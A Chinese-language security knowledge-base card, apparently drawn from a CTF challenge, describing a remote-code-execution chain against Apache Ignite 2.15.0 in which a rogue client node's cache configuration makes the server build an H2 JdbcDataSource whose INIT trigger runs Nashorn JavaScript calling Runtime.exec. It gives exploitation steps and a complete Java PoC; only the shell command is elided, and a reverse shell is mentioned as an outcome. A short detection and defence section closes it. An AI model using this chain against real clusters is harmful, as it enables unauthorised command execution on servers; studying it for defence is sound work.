---
id: web-java-component-apache-ignite-client-config-jdbc-h2-init-rce
title: Apache Ignite 客户端配置注入：IgniteReflectionFactory 构造 JdbcDataSource，H2 INIT 触发 JS 执行
type: scenario
domain: web
path: web/java/component
technique: ignite-client-config-reflection-jdbc-h2-init
tags:
- java
- apache-ignite
- jdbc
- h2
- nashorn
- deserialization
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1141
  verified_at: '2026-12-13T10:03:29+08:00'
  notes: 已对照原文与7张截图核对：ignite-core/ignite-spring 2.15.0 与 h2-1.4.197、IgniteReflectionFactory(JdbcDataSource)+url 属性、jdbc:h2:mem INIT=CREATE TRIGGER AS $$ JS $$ 与原文代码逐行一致；与库内 H2 INIT create alias 等既有卡入口不同，非同链；confidence medium 合理（原文未给 CVE，机制为挑战环境重建）
url: /docs/web/java/component/web-java-component-apache-ignite-client-config-jdbc-h2-init-rce/
draft: false
kb_aliases:
- Apache Ignite 客户端配置 RCE
- IgniteReflectionFactory
- CacheJdbcPojoStoreFactory
- JdbcDataSource H2 INIT
- Ignite 客户端节点攻击服务端
---

## 一句话结论

Apache Ignite 集群会把客户端节点提交的 `CacheConfiguration`（含 `CacheJdbcPojoStoreFactory` 的 `dataSourceFactory`）在服务端处理。攻击者把 `dataSourceFactory` 设成 `IgniteReflectionFactory(h2.jdbcx.JdbcDataSource.class)` 并通过 properties 注入 `url=jdbc:h2:mem:...;INIT=CREATE TRIGGER ... AS $$<javascript>$$`：服务端按反射工厂实例化 `JdbcDataSource`、设置该 URL 并建立 H2 连接，H2 的 `INIT` 在 `CREATE TRIGGER ... AS $$ JavaScript $$` 形态下由 Nashorn 执行任意 Java 代码（`Runtime.exec`），从而以 Ignite 服务端权限执行命令。

## 原理

- **客户端配置被视为可信并下发**：Ignite 客户端节点加入集群时会携带缓存配置；`CacheJdbcPojoStoreFactory#setDataSourceFactory` 允许指定一个"数据源工厂"对象，服务端在加载持久化/缓存存储时会对该工厂求值并实例化数据源。攻击者因此可以控制服务端"要实例化什么类、set 什么属性"。
- **IgniteReflectionFactory 的反射链**：`new IgniteReflectionFactory(JdbcDataSource.class)` + `setProperties(Map("url" -> jdbcUrl))`，服务端处理时会 `new JdbcDataSource()` 并按属性名反射调用 `setUrl(jdbcUrl)`——等价于让服务端用攻击者给的 JDBC URL 连接数据库。
- **H2 INIT 执行**：H2 1.4.197 支持在 JDBC URL 的 `INIT=` 中执行 SQL；`CREATE TRIGGER ... BEFORE SELECT ON INFORMATION_SCHEMA.CATALOGS AS $$ <js> $$` 会在查询该表时编译 JavaScript 触发器；Java 8/11 自带 Nashorn，脚本里 `java.lang.Runtime.getRuntime().exec("bash -c ...")` 直接执行命令。使用 `jdbc:h2:mem:` 则无需目标出网。
- **为什么可行**：整条链没有反序列化 gadget 依赖——利用的是"配置对象里的类名/属性可控"这一反射构造能力；Ignite 默认信任集群内客户端节点的配置对象，H2 默认允许 INIT，Nashorn 默认可用。
- **边界**：需要目标 classpath 上有 H2（本例 h2-1.4.197，且版本支持该语法的 triggers）；JDK 需带 Nashorn（JDK 15+ 已移除）；客户端要能加入集群（discovery 端口可达、或能影响集群配置对象）；若 H2 版本较新/`INIT` 被禁用则需换 H2 利用方式。

## 触发条件

- 目标运行 Apache Ignite（本例 2.15.0），集群允许客户端节点加入且会处理其缓存/store 工厂配置。
- 服务端 classpath 含 H2 1.4.197（或其他支持 `INIT=CREATE TRIGGER ... AS $$ JS $$` 的版本），JDK 带 Nashorn。
- 攻击者能构造 Ignite 客户端节点并向目标 discovery 地址发起连接（如 `TcpDiscoverySpi` + 固定地址/组播）。
- 服务端在处理缓存配置时会实例化 dataSourceFactory（缓存初始化/存储加载路径）。

## 利用步骤

1. 准备 Maven 项目，依赖 `ignite-core`/`ignite-spring` 2.15.0，并把 `h2-1.4.197.jar` 放入 classpath。
2. 构造 `CacheConfiguration`，`setCacheStoreFactory(CacheJdbcPojoStoreFactory)`；工厂的 `dataSourceFactory` 设为 `new IgniteReflectionFactory(JdbcDataSource.class)`，properties 里放 `url`：
   `jdbc:h2:mem:test;MODE=MSSQLServer;INIT=CREATE TRIGGER hhhh BEFORE SELECT ON INFORMATION_SCHEMA.CATALOGS AS $$java.lang.Runtime.getRuntime().exec("bash -c ...")$$`
3. 配置 `TcpDiscoverySpi`（地址指向目标 10000 端口）、`setClientMode(true)`，`Ignition.start(cfg)` 加入集群。
4. 服务端创建/加载缓存并实例化数据源 → 连接 H2 → 触发器编译 JS → 执行命令（反弹 shell 或 `/readflag`）。
5. 低权限时改用 `/readflag` 等专用程序读取 flag。

## PoC

```java
CacheConfiguration<Integer, Integer> cache = new CacheConfiguration<>();
CacheJdbcPojoStoreFactory<Integer, Integer> factory = new CacheJdbcPojoStoreFactory<>();
cache.setName("s");

String js  = "//javascript\njava.lang.Runtime.getRuntime().exec(\"bash -c ...\")";
String url = "jdbc:h2:mem:test;MODE=MSSQLServer;INIT=CREATE TRIGGER hhhh BEFORE SELECT "
           + "ON INFORMATION_SCHEMA.CATALOGS AS $$" + js + "$$";

Map<String, Serializable> props = new HashMap<>();
props.put("url", url);
factory.setDataSourceFactory(new IgniteReflectionFactory<>(JdbcDataSource.class, props));

cache.setCacheStoreFactory(factory);

IgniteConfiguration cfg = new IgniteConfiguration();
cfg.setCacheConfiguration(cache);
cfg.setClientMode(true);
cfg.setDiscoverySpi(new TcpDiscoverySpi().setIpFinder(
    new TcpDiscoveryMulticastIpFinder().setAddresses(
        Collections.singletonList("target:10000"))));
Ignition.start(cfg);
```

## 变体与关联

- [[web-java-component-h2-jdbc-url-filter-bypass-runscript]]、[[web-java-component-h2-init-single-statement-trace-stacked-alias-groovy]]：H2 JDBC URL 的 INIT/别名执行方式；本卡的入口是 Ignite 客户端配置反射构造 JdbcDataSource，H2 只是末端 sink。
- [[web-java-deser-fastjson-mysql-jdbc-autodeserialize]]：另一类"服务端按配置去连 JDBC"的链（MySQL rogue server 返回序列化对象）；本卡走 H2 本地 INIT，不需要出网。
- 变体：Ignite 版本/接口不同（thin client / REST / 缓存配置反序列化）；H2 新版可换 `RUNSCRIPT FROM`、`CREATE ALIAS ... AS Groovy` 等；Nashorn 移除后可换依赖中的脚本引擎或本地 ObjectFactory gadget。

## 检测与防御

- 升级 Apache Ignite 并限制客户端节点：只允许受信节点加入集群，网络层限制 discovery/通信端口；不要把集群暴露到不可信网络。
- 服务端 classpath 移除/升级 H2，禁用 JDBC URL 的 INIT、限制 `CREATE TRIGGER ... AS` 脚本；升级 JDK 移除 Nashorn。
- 监控：Ignite 节点日志中出现异常客户端节点、`JdbcDataSource`/`jdbc:h2:mem:...;INIT=` 特征、由 Ignite 服务进程发起的 `bash -c` 子进程。
- 代码层：对客户端提交的配置对象做类型白名单（禁止任意 `Factory` 类与任意属性反射），避免"配置即代码"。
